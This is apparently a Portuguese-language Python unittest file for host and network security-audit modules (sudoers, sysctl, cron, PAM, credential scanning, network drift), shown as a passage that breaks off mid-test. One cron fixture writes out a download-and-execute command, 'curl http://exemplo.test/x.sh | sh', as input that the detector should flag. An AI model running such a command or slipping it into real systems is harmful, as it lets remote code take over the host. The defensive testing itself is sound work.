"""Testes do lote H02 (grupo H): rede e segurança operacional.

Fixtures sintéticas em memória; nenhuma requisição sai para a
rede e nenhum disco real é acessado. Os testes cobrem todas as
funções públicas dos módulos service_audit, credential_audit,
network_posture e secure_config_cand_h1, com caminho normal e
pelo menos um caso de erro/limite por função quando aplicável.
"""

import hashlib
import unittest

from garbage_intel.errors import ValidationError
from garbage_intel.modules import credential_audit as cred
from garbage_intel.modules import network_posture as netp
from garbage_intel.modules import secure_config_cand_h1 as scfg
from garbage_intel.modules import service_audit as svc


def _severities(result):
    """Conjunto de severidades presentes nos achados."""
    return {item["severity"] for item in result["findings"]}


def _checks(result):
    """Conjunto de códigos de achado presentes."""
    return {item["check"] for item in result["findings"]}


GOOD_SYSCTL = "\n".join([
    "net.ipv4.ip_forward = 0",
    "net.ipv4.conf.all.send_redirects = 0",
    "net.ipv4.conf.default.send_redirects = 0",
    "net.ipv4.conf.all.accept_redirects = 0",
    "net.ipv4.conf.default.accept_redirects = 0",
    "net.ipv4.conf.all.accept_source_route = 0",
    "net.ipv4.conf.default.accept_source_route = 0",
    "net.ipv4.conf.all.log_martians = 1",
    "net.ipv4.conf.all.rp_filter = 1",
    "net.ipv4.conf.default.rp_filter = 1",
    "net.ipv4.icmp_echo_ignore_broadcasts = 1",
    "net.ipv4.tcp_syncookies = 1",
    "net.ipv6.conf.all.accept_redirects = 0",
    "kernel.randomize_va_space = 2",
    "kernel.dmesg_restrict = 1",
    "kernel.kptr_restrict = 2",
    "fs.suid_dumpable = 0",
])


class ServiceAuditTest(unittest.TestCase):
    def test_audit_sudoers_nopasswd(self):
        result = svc.audit_sudoers_file("pablo ALL=(ALL) NOPASSWD: ALL\n")
        self.assertIn("alta", _severities(result))
        self.assertIn("sudoers_nopasswd", _checks(result))

    def test_audit_sudoers_root_equivalent_and_clean(self):
        result = svc.audit_sudoers_file("pablo ALL=(ALL) ALL\n")
        self.assertIn("sudoers_root_equivalent", _checks(result))
        clean = svc.audit_sudoers_file("pablo ALL=(ALL) /usr/bin/apt\n")
        self.assertEqual(clean["total"], 0)

    def test_audit_sudoers_bad_input(self):
        with self.assertRaises(ValidationError):
            svc.audit_sudoers_file(123)

    def test_parse_sysctl_good_and_bad(self):
        self.assertEqual(svc.parse_sysctl_audit(GOOD_SYSCTL)["total"], 0)
        bad = svc.parse_sysctl_audit("net.ipv4.ip_forward = 1\nkernel.randomize_va_space = 0\n")
        self.assertIn("sysctl_insecure", _checks(bad))
        self.assertIn("alta", _severities(bad))

    def test_parse_sysctl_missing_key(self):
        result = svc.parse_sysctl_audit("net.ipv4.ip_forward = 0\n")
        self.assertIn("sysctl_missing", _checks(result))

    def test_systemd_service_exposure(self):
        text = "telnetd 0.0.0.0:23\nsshd 0.0.0.0:22\nmysqld 127.0.0.1:3306\n"
        result = svc.systemd_service_exposure_audit(text)
        self.assertIn("service_exposed_risky", _checks(result))
        self.assertIn("service_local_only", _checks(result))
        self.assertEqual(len(result["listeners"]), 3)

    def test_systemd_service_exposure_bad_input(self):
        with self.assertRaises(ValidationError):
            svc.systemd_service_exposure_audit(None)

    def test_cron_job_risk(self):
        risky = svc.cron_job_risk_report("* * * * * curl http://exemplo.test/x.sh | sh\n")
        self.assertEqual(risky["jobs"][0]["score"], 75)
        self.assertIn("alta", _severities(risky))
        clean = svc.cron_job_risk_report("0 3 * * * /usr/bin/backup-local\n")
        self.assertEqual(clean["total"], 0)

    def test_cron_system_crontab_with_user(self):
        result = svc.cron_job_risk_report("0 3 * * * root /usr/bin/backup-local\n")
        self.assertEqual(result["jobs"][0]["user"], "root")

    def test_parse_fstab(self):
        bad = svc.parse_fstab_audit("/dev/sda1 /tmp ext4 defaults 0 0\n")
        self.assertIn("fstab_missing_option", _checks(bad))
        good = svc.parse_fstab_audit("/dev/sda1 /tmp ext4 nosuid,nodev,noexec 0 0\n")
        self.assertNotIn("fstab_missing_option", _checks(good))

    def test_parse_fstab_malformed(self):
        result = svc.parse_fstab_audit("apenas-um-campo\n")
        self.assertIn("fstab_malformed", _checks(result))

    def test_parse_login_defs(self):
        bad = svc.parse_login_defs_audit("PASS_MAX_DAYS\t180\nPASS_MIN_DAYS\t0\nUMASK\t\t022\nUID_MIN\t\t500\n")
        self.assertIn("login_defs_max_days", _checks(bad))
        self.assertIn("login_defs_umask", _checks(bad))
        good = svc.parse_login_defs_audit("PASS_MAX_DAYS\t90\nPASS_MIN_DAYS\t1\nPASS_WARN_AGE\t7\nUMASK\t\t027\nUID_MIN\t\t1000\n")
        self.assertEqual(good["total"], 0)

    def test_parse_pam_nullok_and_clean(self):
        bad = svc.parse_pam_config_audit("auth required pam_unix.so nullok\n")
        self.assertIn("pam_nullok", _checks(bad))
        self.assertIn("pam_no_lockout", _checks(bad))
        good = svc.parse_pam_config_audit(
            "auth required pam_faillock.so deny=5\n"
            "auth required pam_unix.so remember=5\n"
            "password required pam_pwquality.so\n"
        )
        self.assertEqual(good["total"], 0)

    def test_parse_kernel_cmdline(self):
        bad = svc.parse_kernel_cmdline_audit("BOOT_IMAGE=/vmlinuz mitigations=off audit=0 selinux=0")
        self.assertIn("cmdline_mitigations_off", _checks(bad))
        self.assertIn("cmdline_audit_off", _checks(bad))
        good = svc.parse_kernel_cmdline_audit("BOOT_IMAGE=/vmlinuz lockdown=integrity audit=1")
        self.assertEqual(good["total"], 0)
        with self.assertRaises(ValidationError):
            svc.parse_kernel_cmdline_audit("   ")

    def test_parse_grub_config(self):
        bad = svc.parse_grub_config_audit("GRUB_TIMEOUT=10\nGRUB_CMDLINE_LINUX=\"mitigations=off\"\n")
        self.assertIn("grub_no_password", _checks(bad))
        self.assertIn("grub_timeout_high", _checks(bad))
        self.assertIn("grub_insecure_cmdline", _checks(bad))
        good = svc.parse_grub_config_audit("set superusers=\"pablo\"\npassword_pbkdf2 pablo grub.pbkdf2.xxx\nGRUB_TIMEOUT=5\n")
        self.assertEqual(good["total"], 0)

    def test_parse_hosts_file(self):
        bad = svc.parse_hosts_file_audit("127.0.0.1 localhost\n1.2.3.4 google.com\n")
        self.assertIn("hosts_suspicious_redirect", _checks(bad))
        dup = svc.parse_hosts_file_audit("127.0.0.1 localhost\n127.0.0.1 localhost\n")
        self.assertIn("hosts_duplicate", _checks(dup))
        clean = svc.parse_hosts_file_audit("127.0.0.1 localhost\n0.0.0.0 ads.exemplo.test\n")
        self.assertEqual(clean["total"], 1)  # só o bloqueio, info

    def test_parse_resolv_conf(self):
        self.assertIn("resolv_no_nameserver", _checks(svc.parse_resolv_conf_audit("search exemplo.test\n")))
        result = svc.parse_resolv_conf_audit("nameserver 8.8.8.8\nnameserver 1.1.1.1\n")
        self.assertEqual(result["nameservers"], ["8.8.8.8", "1.1.1.1"])
        many = svc.parse_resolv_conf_audit("nameserver 1.1.1.1\nnameserver 8.8.8.8\nnameserver 9.9.9.9\nnameserver 208.67.222.222\n")
        self.assertIn("resolv_too_many_nameservers", _checks(many))

    def test_parse_nsswitch(self):
        bad = svc.parse_nsswitch_audit("passwd: files\n hosts: dns files\n")
        self.assertIn("nsswitch_dns_before_files", _checks(bad))
        good = svc.parse_nsswitch_audit("passwd: files\n group: files\n hosts: files dns\n")
        self.assertEqual(good["total"], 0)

    def test_parse_ntp_config(self):
        bad = svc.parse_ntp_config_audit("server 0.pool.ntp.org iburst\n")
        self.assertIn("ntp_few_servers", _checks(bad))
        self.assertIn("ntp_no_restrict", _checks(bad))
        good = svc.parse_ntp_config_audit(
            "server 0.pool.ntp.org iburst\nserver 1.pool.ntp.org iburst\n"
            "restrict default nomodify notrap\nkeys /etc/ntp.keys\n"
        )
        self.assertEqual(good["total"], 0)

    def test_parse_snmp_config(self):
        bad = svc.parse_snmp_config_audit("rocommunity public default\nrwcommunity private\n")
        self.assertIn("snmp_default_community", _checks(bad))
        self.assertIn("snmp_write_community", _checks(bad))
        good = svc.parse_snmp_config_audit("rocommunity SegredoForte1 192.168.1.0/24\n")
        self.assertEqual(good["total"], 0)

    def test_parse_bind_config(self):
        bad = svc.parse_bind_config_audit('options { recursion yes; allow-transfer { any; }; };\n')
        self.assertIn("bind_recursion_open", _checks(bad))
        self.assertIn("bind_allow_transfer_any", _checks(bad))
        good = svc.parse_bind_config_audit('options { recursion no; allow-transfer { none; }; };\n')
        self.assertEqual(good["total"], 0)

    def test_parse_dhcp_server_config(self):
        bad = svc.parse_dhcp_server_config_audit("subnet 192.168.1.0 netmask 255.255.255.0 {\n range 192.168.1.10 192.168.1.250;\n}\n")
        self.assertIn("dhcp_wide_range", _checks(bad))
        good = svc.parse_dhcp_server_config_audit(
            "authoritative;\nsubnet 192.168.1.0 netmask 255.255.255.0 {\n range 192.168.1.10 192.168.1.50;\n default-lease-time 3600;\n}\n"
        )
        self.assertEqual(good["total"], 0)

    def test_parse_openvpn_config(self):
        bad = svc.parse_openvpn_config_audit("cipher BF-CBC\nauth SHA1\ncomp-lzo\n")
        self.assertIn("openvpn_weak_cipher", _checks(bad))
        self.assertIn("openvpn_weak_auth", _checks(bad))
        self.assertIn("openvpn_no_tls_auth", _checks(bad))
        good = svc.parse_openvpn_config_audit("cipher AES-256-GCM\nauth SHA256\ntls-crypt ta.key\n")
        self.assertEqual(good["total"], 0)

    def test_parse_wireguard_config(self):
        bad = svc.parse_wireguard_config_audit(
            "[Interface]\nPrivateKey = AAA=\n[Peer]\nAllowedIPs = 0.0.0.0/0\nPersistentKeepalive = 0\n"
        )
        self.assertIn("wireguard_full_tunnel", _checks(bad))
        self.assertIn("wireguard_keepalive_off", _checks(bad))
        good = svc.parse_wireguard_config_audit(
            "[Interface]\nPrivateKey = AAA=\nListenPort = 51820\n"
            "[Peer]\nPublicKey = BBB=\nAllowedIPs = 10.0.0.2/32\nPersistentKeepalive = 25\n"
        )
        self.assertEqual(good["total"], 0)

    def test_cis_linux_baseline(self):
        result = svc.cis_linux_baseline_check({
            "sudoers": "pablo ALL=(ALL) NOPASSWD: ALL\n",
            "sysctl": GOOD_SYSCTL,
            "fonte_desconhecida": "x",
        })
        self.assertIn("CIS 5.2", {item["control"] for item in result["findings"]})
        self.assertEqual(result["ignored_sources"], ["fonte_desconhecida"])
        with self.assertRaises(ValidationError):
            svc.cis_linux_baseline_check({})
        with self.assertRaises(ValidationError):
            svc.cis_linux_baseline_check("nao-dict")

    def test_cis_router_baseline(self):
        bad = svc.cis_router_baseline_check("enable password cisco\nip http server\ntransport input telnet\n")
        self.assertIn("cis_router_enable_password", _checks(bad))
        self.assertIn("cis_router_http_server", _checks(bad))
        good = svc.cis_router_baseline_check(
            "enable secret x\nservice password-encryption\nip http secure-server\n"
            "aaa new-model\nlogging buffered\nbanner motd # aviso\nip ssh version 2\n"
        )
        self.assertEqual(good["counts"]["alta"], 0)
        self.assertEqual(good["counts"]["media"], 0)
        self.assertIn("cis_router_https_server", _checks(good))

    def test_service_hardening_report(self):
        text = (
            "telnet.service loaded active running Telnet\n"
            "cups.service loaded active running CUPS\n"
            "sshd.service loaded active running OpenSSH\n"
            "cron.service loaded inactive dead Cron\n"
        )
        result = svc.service_hardening_report(text)
        self.assertIn("service_unnecessary", _checks(result))
        self.assertIn("service_review", _checks(result))
        self.assertEqual(len(result["services"]), 3)

    def test_setuid_binary_inventory(self):
        text = "/usr/bin/sudo 4755\n/tmp/evil 4755\n/usr/bin/custom-tool 4755\n"
        result = svc.setuid_binary_inventory(text)
        self.assertIn("setuid_in_tmp", _checks(result))
        self.assertIn("setuid_unusual", _checks(result))
        self.assertIn("setuid_known", _checks(result))
        symbolic = svc.setuid_binary_inventory("-rwsr-xr-x 1 root root 100 Jan 1 00:00 /usr/bin/sudo\n")
        self.assertEqual(len(symbolic["inventory"]), 1)

    def test_world_writable_file_report(self):
        result = svc.world_writable_file_report("/etc/passwd 666\n/tmp/arquivo 666\n")
        self.assertIn("world_writable_sensitive", _checks(result))
        self.assertIn("world_writable_file", _checks(result))
        dirs = svc.world_writable_file_report("drwxrwxrwx 2 root root 4096 Jan 1 00:00 /srv/compartilhado\n")
        self.assertIn("world_writable_dir_no_sticky", _checks(dirs))

    def test_kernel_module_audit(self):
        result = svc.kernel_module_audit("dccp 12345 0\next4 500000 1\n", allowed_modules=["ext4"])
        self.assertIn("kernel_module_risky", _checks(result))
        result2 = svc.kernel_module_audit("foo 1 0\nbar 2 0\n", allowed_modules=["foo"])
        self.assertIn("kernel_module_not_allowed", _checks(result2))
        with self.assertRaises(ValidationError):
            svc.kernel_module_audit("foo 1 0\n", allowed_modules="foo")

    def test_boot_integrity_audit(self):
        bad = svc.boot_integrity_audit("SecureBoot disabled\nBoot0001* Linux\n")
        self.assertIn("boot_secureboot_disabled", _checks(bad))
        good = svc.boot_integrity_audit("SecureBoot enabled\nBoot0001* Linux\nBootOrder: 0001\n")
        self.assertEqual(good["total"], 0)
        self.assertEqual(good["secure_boot"], "enabled")

    def test_user_account_audit(self):
        text = (
            "root:x:0:0:root:/root:/bin/bash\n"
            "evil:x:0:0::/root:/bin/bash\n"
            "nopass::1001:1001::/home/nopass:/bin/bash\n"
            "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
        )
        result = svc.user_account_audit(text)
        self.assertIn("passwd_extra_uid0", _checks(result))
        self.assertIn("passwd_empty_password", _checks(result))
        clean = svc.user_account_audit("root:x:0:0:root:/root:/bin/bash\npablo:x:1000:1000::/home/pablo:/bin/bash\n")
        self.assertEqual(clean["total"], 0)

    def test_password_policy_audit(self):
        pam = "auth required pam_faillock.so deny=5\nauth required pam_unix.so remember=5\npassword required pam_pwquality.so\n"
        defs = "PASS_MAX_DAYS\t90\n"
        result = svc.password_policy_audit(pam, defs)
        self.assertEqual(result["passed"], 5)
        bad = svc.password_policy_audit("auth required pam_unix.so nullok\n", "PASS_MAX_DAYS\t180\n")
        self.assertEqual(bad["failed"], 5)

    def test_session_timeout_audit(self):
        bad = svc.session_timeout_audit("TMOUT=1800\nClientAliveInterval 0\nClientAliveCountMax 5\n")
        self.assertIn("session_tmout_high", _checks(bad))
        self.assertIn("session_clientalive_zero", _checks(bad))
        good = svc.session_timeout_audit("TMOUT=600\nClientAliveInterval 300\nClientAliveCountMax 3\n")
        self.assertEqual(good["total"], 0)
        missing = svc.session_timeout_audit("PATH=/usr/bin\n")
        self.assertIn("session_no_tmout", _checks(missing))

    def test_auditd_config_audit(self):
        good = svc.auditd_config_audit(
            "-w /etc/passwd -p wa\n-w /etc/shadow -p wa\n-w /etc/sudoers -p wa\n"
            "-w /etc/ssh/sshd_config -p wa\n-w /etc/group -p wa\n-w /var/log -p wa\n"
            "-a always,exit -F arch=b64 -S execve -S open -S openat -S chmod -S fchmod "
            "-S chown -S setuid -S mount -S unlink -S init_module -S delete_module\n-e 2\n"
        )
        self.assertEqual(good["total"], 0)
        bad = svc.auditd_config_audit("-w /etc/passwd -p wa\n")
        self.assertIn("auditd_missing_watch", _checks(bad))
        self.assertIn("auditd_not_immutable", _checks(bad))


# ---------------------------------------------------------------------------
# credential_audit


class CredentialAuditTest(unittest.TestCase):
    def test_scan_env_file_secrets(self):
        result = cred.scan_env_file_secrets("DB_PASSWORD=hunter2\nDEBUG=true\n")
        self.assertIn("env_secret_variable", _checks(result))
        self.assertNotIn("hunter2", str(result))
        clean = cred.scan_env_file_secrets("DEBUG=true\nAPP_NAME=garbeige\n")
        self.assertEqual(clean["total"], 0)

    def test_scan_env_file_aws_key(self):
        result = cred.scan_env_file_secrets("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n")
        self.assertIn("env_secret_pattern_aws_access_key", _checks(result))
        self.assertNotIn("AKIAIOSFODNN7EXAMPLE", str(result))

    def test_scan_env_file_bad_input(self):
        with self.assertRaises(ValidationError):
            cred.scan_env_file_secrets(b"bytes")

    def test_scan_config_file_secrets(self):
        result = cred.scan_config_file_secrets("token = ghp_abcdefghijklmnopqrst\n")
        self.assertIn("secret_pattern_github_token", _checks(result))
        self.assertNotIn("ghp_abcdefghijklmnopqrst", str(result))
        self.assertEqual(cred.scan_config_file_secrets("name = app\n")["total"], 0)

    def test_scan_shell_history_secrets(self):
        result = cred.scan_shell_history_secrets("curl -u admin:senha123 https://exemplo.test\nls -la\n")
        self.assertIn("history_basic_auth", _checks(result))
        self.assertNotIn("senha123", str(result))
        self.assertIn("history_password_flag", _checks(cred.scan_shell_history_secrets("mysqldump --password=segredo db\n")))
        self.assertEqual(cred.scan_shell_history_secrets("ls -la\ncd /tmp\n")["total"], 0)

    def test_scan_git_config_secrets(self):
        result = cred.scan_git_config_secrets("[remote \"origin\"]\n\turl = https://user:senha@github.com/x/y.git\n")
        self.assertIn("git_url_credentials", _checks(result))
        self.assertNotIn("senha", str(result))
        self.assertIn("git_credential_store", _checks(cred.scan_git_config_secrets("[credential]\n\thelper = store\n")))

    def test_ssh_private_key_permission_audit(self):
        bad = cred.ssh_private_key_permission_audit("/home/u/.ssh/id_rsa 644 root\n")
        self.assertIn("ssh_key_too_open", _checks(bad))
        good = cred.ssh_private_key_permission_audit("/home/u/.ssh/id_rsa 600 root\n")
        self.assertEqual(good["total"], 0)

    def test_ssh_key_strength_audit(self):
        bad = cred.ssh_key_strength_audit("1024 SHA256:abc user@host (RSA)\n")
        self.assertIn("ssh_key_rsa_short", _checks(bad))
        dsa = cred.ssh_key_strength_audit("1024 SHA256:abc (DSA)\n")
        self.assertIn("ssh_key_dsa", _checks(dsa))
        good = cred.ssh_key_strength_audit("256 SHA256:abc user@host (ED25519)\n")
        self.assertEqual(good["total"], 0)

    def test_ssh_key_deployment_inventory(self):
        key = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 exemplo\n"
        result = cred.ssh_key_deployment_inventory(key + key)
        self.assertIn("ssh_key_duplicated", _checks(result))
        self.assertEqual(result["total_keys"], 2)
        single = cred.ssh_key_deployment_inventory(key)
        self.assertEqual(single["total"], 0)

    def test_gpg_key_audit(self):
        expired = cred.gpg_key_audit("pub rsa2048 2020-01-01 [SC] [expires: 2020-06-01]\nuid Pablo\n")
        self.assertIn("gpg_key_expired", _checks(expired))
        dsa = cred.gpg_key_audit("pub dsa1024 2020-01-01 [SC] [expires: 2030-01-01]\n")
        self.assertIn("gpg_key_dsa", _checks(dsa))
        good = cred.gpg_key_audit("pub rsa4096 2024-01-01 [SC] [expires: 2030-01-01]\nuid Pablo\n")
        self.assertEqual(good["total"], 0)

    def test_password_hash_algorithm_audit(self):
        bad = cred.password_hash_algorithm_audit("user:$1$salt$hash:19500:0:99999:7:::\n")
        self.assertIn("shadow_weak_hash", _checks(bad))
        self.assertNotIn("$1$salt$hash", str(bad))
        locked = cred.password_hash_algorithm_audit("user:!:19500:0:99999:7:::\n")
        self.assertIn("shadow_account_locked", _checks(locked))
        empty = cred.password_hash_algorithm_audit("user::19500:0:99999:7:::\n")
        self.assertIn("shadow_empty_password", _checks(empty))
        good = cred.password_hash_algorithm_audit("user:$6$salt$hash:19500:0:99999:7:::\n")
        self.assertEqual(good["total"], 0)

    def test_shadow_permission_audit(self):
        bad = cred.shadow_permission_audit("/etc/shadow 644 root\n/etc/gshadow 640 root\n")
        self.assertIn("shadow_world_readable", _checks(bad))
        good = cred.shadow_permission_audit("/etc/shadow 640 root\n/etc/gshadow 640 root\n")
        self.assertEqual(good["total"], 0)
        empty = cred.shadow_permission_audit("nada aqui\n")
        self.assertIn("shadow_no_entries", _checks(empty))

    def test_api_key_pattern_scan(self):
        result = cred.api_key_pattern_scan("chave = AKIAIOSFODNN7EXAMPLE\n")
        self.assertIn("secret_pattern_aws_access_key", _checks(result))
        self.assertEqual(cred.api_key_pattern_scan("ola mundo\n")["total"], 0)

    def test_aws_credential_file_audit(self):
        text = "[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\naws_secret_access_key = segredo\nregion = us-east-1\n"
        result = cred.aws_credential_file_audit(text)
        self.assertIn("aws_long_lived_key", _checks(result))
        good = cred.aws_credential_file_audit(text + "aws_session_token = token\n")
        self.assertEqual(good["total"], 0)

    def test_cloud_credential_expiry_report(self):
        items = [
            {"name": "chave-a", "provider": "aws", "expires_at": "2026-12-10"},
            {"name": "chave-b", "provider": "aws", "expires_at": "2027-06-01"},
        ]
        result = cred.cloud_credential_expiry_report(items, reference_date="2026-12-06")
        self.assertEqual(result["credentials"][0]["days_left"], 4)
        self.assertIn("credential_expiring_soon", _checks(result))
        self.assertEqual(cred.cloud_credential_expiry_report(items, reference_date="2026-01-01")["total"], 0)
        with self.assertRaises(ValidationError):
            cred.cloud_credential_expiry_report("{json invalido")
        with self.assertRaises(ValidationError):
            cred.cloud_credential_expiry_report("nao-lista")

    def test_certificate_private_key_exposure(self):
        result = cred.certificate_private_key_exposure("/var/www/html/server.key\n/etc/ssl/private/server.key\n")
        self.assertIn("private_key_in_webdir", _checks(result))
        self.assertEqual(len(result["exposed"]), 2)
        self.assertEqual(cred.certificate_private_key_exposure("/etc/ssl/certs/cert.pem\n")["total"], 0)

    def test_tls_private_key_permission_audit(self):
        bad = cred.tls_private_key_permission_audit("/etc/ssl/private/key.pem 644 root\n")
        self.assertIn("tls_key_world_readable", _checks(bad))
        good = cred.tls_private_key_permission_audit("/etc/ssl/private/key.pem 600 root\n")
        self.assertEqual(good["total"], 0)

    def test_secret_in_backup_detect(self):
        result = cred.secret_in_backup_detect("/backup/home/.env\n/backup/readme.txt\n/backup/db.sql.gz\n")
        self.assertEqual(result["total"], 2)
        self.assertEqual(cred.secret_in_backup_detect("/backup/readme.txt\n")["total"], 0)

    def test_docker_env_secret_audit(self):
        compose = (
            "services:\n  app:\n    image: app:1\n    environment:\n"
            "      - DB_PASSWORD=segredo\n      - DEBUG=true\n"
        )
        result = cred.docker_env_secret_audit(compose)
        self.assertIn("docker_env_secret", _checks(result))
        self.assertNotIn("segredo", str(result))
        self.assertEqual(cred.docker_env_secret_audit("services:\n  app:\n    image: app:1\n")["total"], 0)

    def test_kubernetes_secret_manifest_audit(self):
        plain = "apiVersion: v1\nkind: Secret\nmetadata:\n  name: app\nstringData:\n  password: segredo\n"
        result = cred.kubernetes_secret_manifest_audit(plain)
        self.assertIn("k8s_secret_plaintext", _checks(result))
        self.assertNotIn("segredo", str(result))
        b64 = "apiVersion: v1\nkind: Secret\nmetadata:\n  name: app\ndata:\n  password: cGFzc3dvcmQ=\n"
        result2 = cred.kubernetes_secret_manifest_audit(b64)
        self.assertIn("k8s_secret_base64", _checks(result2))
        configmap = cred.kubernetes_secret_manifest_audit("apiVersion: v1\nkind: ConfigMap\ndata:\n  key: valor\n")
        self.assertEqual(configmap["total"], 0)

    def test_credential_reuse_detect(self):
        csv_text = "site,username,password\na.test,u1,mesma-senha\nb.test,u2,mesma-senha\nc.test,u3,outra-senha\n"
        result = cred.credential_reuse_detect(csv_text)
        self.assertIn("credential_reused", _checks(result))
        self.assertNotIn("mesma-senha", str(result))
        self.assertEqual(result["reused_groups"], 1)
        clean = cred.credential_reuse_detect("site,username,password\na.test,u1,senha-a\nb.test,u2,senha-b\n")
        self.assertEqual(clean["total"], 0)
        with self.assertRaises(ValidationError):
            cred.credential_reuse_detect("site,username\nx,y\n")

    def test_breached_password_check_offline(self):
        digest = hashlib.sha1(b"password").hexdigest()
        suffix = digest[5:].upper()
        hibp = f"{suffix}:100\nABCDEF0123456789ABCDEF0123456789ABCD:3\n"
        result = cred.breached_password_check_offline(digest + "\n", hibp)
        self.assertIn("password_breached", _checks(result))
        self.assertEqual(result["checked"][0]["breach_count"], 100)
        other = hashlib.sha1(b"senha-forte-unica-xyz").hexdigest()
        self.assertEqual(cred.breached_password_check_offline(other + "\n", hibp)["total"], 0)
        with self.assertRaises(ValidationError):
            cred.breached_password_check_offline("nao-e-um-hash\n", hibp)

    def test_default_credential_audit(self):
        csv_text = "host,service,username,password\n192.168.1.1,http,admin,admin\n192.168.1.2,ssh,pablo,senha-forte\n"
        result = cred.default_credential_audit(csv_text)
        self.assertIn("default_credential_in_use", _checks(result))
        self.assertEqual(result["checked"], 2)
        clean = cred.default_credential_audit("host,service,username,password\n192.168.1.2,ssh,pablo,senha-forte\n")
        self.assertEqual(clean["total"], 0)
        custom = cred.default_credential_audit(
            "host,service,username,password\nh,ssh,admin,segredo-padrao\n",
            defaults=[("admin", "segredo-padrao")],
        )
        self.assertIn("default_credential_in_use", _checks(custom))
        with self.assertRaises(ValidationError):
            cred.default_credential_audit(csv_text, defaults="admin")

    def test_wifi_psk_strength_audit(self):
        text = "[connection]\nid=Casa\n[wifi-security]\npsk=12345678\n"
        result = cred.wifi_psk_strength_audit(text)
        self.assertIn("wifi_psk_weak", _checks(result))
        self.assertNotIn("12345678", str(result))
        good = cred.wifi_psk_strength_audit("[connection]\nid=Casa\n[wifi-security]\npsk=Tr0ub4dor&3xemploForte\n")
        self.assertEqual(good["total"], 0)

    def test_token_expiry_report(self):
        items = [{"name": "token-a", "service": "api", "expires_at": "2026-12-08"}]
        result = cred.token_expiry_report(items, reference_date="2026-12-06")
        self.assertEqual(result["tokens"][0]["days_left"], 2)
        self.assertIn("credential_expiring_soon", _checks(result))
        with self.assertRaises(ValidationError):
            cred.token_expiry_report("nao-e-json-valido")
        with self.assertRaises(ValidationError):
            cred.token_expiry_report([{"name": "x", "expires_at": "2026-12-08"}], reference_date="invalida")

    def test_vault_export_audit(self):
        csv_text = (
            "name,username,password,last_modified\n"
            "site-a,u1,123,2024-01-01\n"
            "site-b,u2,senha-duplicada,2026-01-01\n"
            "site-c,u3,senha-duplicada,2026-01-01\n"
        )
        result = cred.vault_export_audit(csv_text)
        self.assertIn("vault_weak_password", _checks(result))
        self.assertIn("vault_duplicate_password", _checks(result))
        self.assertIn("vault_stale_entry", _checks(result))
        self.assertNotIn("senha-duplicada", str(result))
        clean = cred.vault_export_audit("name,username,password,last_modified\nsite-a,u1,senha-forte-1,2026-11-01\n")
        self.assertEqual(clean["total"], 0)

    def test_totp_seed_audit(self):
        result = cred.totp_seed_audit("otpauth://totp/Exemplo:conta?secret=JBSWY3DPEHPK3PXP&issuer=Exemplo\n")
        self.assertIn("totp_seed_otpauth", _checks(result))
        self.assertNotIn("JBSWY3DPEHPK3PXP", str(result))
        seed = cred.totp_seed_audit("totp_secret = JBSWY3DPEHPK3PXP\n")
        self.assertIn("totp_seed_plaintext", _checks(seed))
        self.assertEqual(cred.totp_seed_audit("nome = exemplo\n")["total"], 0)


# ---------------------------------------------------------------------------
# network_posture


HOSTS = [
    {"ip": "192.168.1.1", "hostname": "roteador", "ports": [22, 80, 443], "services": ["ssh", "http"], "exposed": True},
    {"ip": "192.168.1.10", "hostname": "srv", "ports": [22, 3306], "services": ["ssh", "database"], "exposed": False},
    {"ip": "192.168.1.20", "hostname": "pc", "ports": [445], "services": ["smb"], "exposed": False},
]


class NetworkPostureTest(unittest.TestCase):
    def test_network_baseline_snapshot(self):
        snapshot = netp.network_baseline_snapshot(HOSTS)
        self.assertEqual(snapshot["hosts"], 3)
        self.assertEqual(snapshot["total_open_ports"], 6)
        self.assertTrue(snapshot["snapshot_id"])
        self.assertEqual(snapshot["inventory"][0]["ip"], "192.168.1.1")
        with self.assertRaises(ValidationError):
            netp.network_baseline_snapshot("nao-lista")
        with self.assertRaises(ValidationError):
            netp.network_baseline_snapshot(["nao-dict"])

    def test_network_drift_report(self):
        baseline = netp.network_baseline_snapshot(HOSTS)
        changed = [
            {"ip": "192.168.1.1", "ports": [22, 80, 443, 23], "services": ["ssh", "http"], "exposed": True},
            {"ip": "192.168.1.10", "ports": [22, 3306], "services": ["ssh", "database"]},
            {"ip": "192.168.1.99", "ports": [22], "services": ["ssh"]},
        ]
        current = netp.network_baseline_snapshot(changed)
        result = netp.network_drift_report(baseline, current)
        self.assertTrue(result["drift"])
        self.assertEqual(result["added_hosts"], ["192.168.1.99"])
        self.assertEqual(result["removed_hosts"], ["192.168.1.20"])
        self.assertEqual(result["port_changes"][0]["opened"], [23])
        same = netp.network_drift_report(baseline, baseline)
        self.assertFalse(same["drift"])
        with self.assertRaises(ValidationError):
            netp.network_drift_report([], current)

    def test_attack_surface_summary(self):
        result = netp.attack_surface_summary(HOSTS)
        self.assertEqual(result["exposed_host_count"], 1)
        self.assertEqual(result["total_open_ports"], 6)
        self.assertIn((22, 2), result["top_ports"])
        self.assertEqual(result["external_ports"], [22, 80, 443])

    def test_exposure_score_compute(self):
        result = netp.exposure_score_compute(HOSTS)
        self.assertEqual(result["per_host"][0]["ip"], "192.168.1.1")  # maior pontuação
        self.assertGreater(result["network_score"], 0)
        self.assertEqual(netp.exposure_score_compute([])["network_score"], 0.0)
        telnet = netp.exposure_score_compute([{"ip": "10.0.0.1", "ports": [23], "exposed": True}])
        self.assertEqual(telnet["per_host"][0]["score"], 20)

    def test_remediation_priority_rank(self):
        findings = [
            {"key": "a", "severity": "media", "effort": "baixo"},
            {"key": "b", "severity": "alta", "effort": "alto"},
            {"key": "c", "severity": "alta", "effort": "baixo"},
        ]
        result = netp.remediation_priority_rank(findings)
        self.assertEqual(result["ranked"][0]["key"], "c")
        self.assertEqual(result["ranked"][1]["key"], "a")
        with self.assertRaises(ValidationError):
            netp.remediation_priority_rank([{"key": "x"}, "nao-dict"])

    def test_network_posture_report(self):
        findings = [{"key": "open_telnet", "severity": "alta"}, {"key": "x", "severity": "baixa"}]
        result = netp.network_posture_report(HOSTS, findings)
        self.assertEqual(result["finding_counts"]["alta"], 1)
        self.assertEqual(result["verdict"], "ruim")
        clean = netp.network_posture_report([{"ip": "192.168.1.5", "ports": [], "services": []}], [])
        self.assertEqual(clean["verdict"], "boa")

    def test_scan_schedule_gap_report(self):
        subnets = ["192.168.1.0/24", "192.168.2.0/24", "10.0.0.0/24"]
        scans = [
            {"subnet": "192.168.1.0/24", "scanned_at": "2026-12-01"},
